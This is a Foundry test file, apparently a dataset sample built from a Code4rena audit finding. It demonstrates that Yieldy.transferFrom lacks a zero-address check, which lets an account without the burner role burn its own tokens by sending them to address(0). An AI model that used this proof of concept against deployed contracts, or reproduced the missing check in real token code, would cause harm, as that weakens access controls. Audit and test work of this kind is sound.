// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2022-06-yieldy__M11
// Bug: Yieldy.transferFrom lacks a non-zero _to address check, allowing unprivileged callers to burn/lock tokens at address(0) and bypass onlyRole(MINTER_BURNER_ROLE) on burn().
// Test shows an attacker without MINTER_BURNER_ROLE (who cannot call burn) calling transferFrom(attacker, address(0), amount) to send tokens to address(0).
pragma solidity ^0.8.9;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2022-06-yieldy/M11_Yieldy.sol";

contract Yieldy_poc is Test {
    Yieldy yieldy;
    address attacker = address(0xBEEF);

    function setUp() public {
        yieldy = new Yieldy();
        yieldy.initialize("Yieldy", "YLD", 18);
        yieldy.initializeStakingContract(address(this));
        yieldy.mint(attacker, 100e18);
    }

    function test_transferFrom_burn_bypass() public {
        assertFalse(yieldy.hasRole(yieldy.MINTER_BURNER_ROLE(), attacker));
        assertEq(yieldy.balanceOf(attacker), 100e18);
        assertEq(yieldy.balanceOf(address(0)), 0);

        vm.startPrank(attacker);
        vm.expectRevert();
        yieldy.burn(attacker, 100e18);

        yieldy.approve(attacker, 100e18);
        bool ok = yieldy.transferFrom(attacker, address(0), 100e18);
        assertTrue(ok);
        vm.stopPrank();

        assertEq(yieldy.balanceOf(attacker), 0);
        assertEq(yieldy.balanceOf(address(0)), 100e18);
    }
}
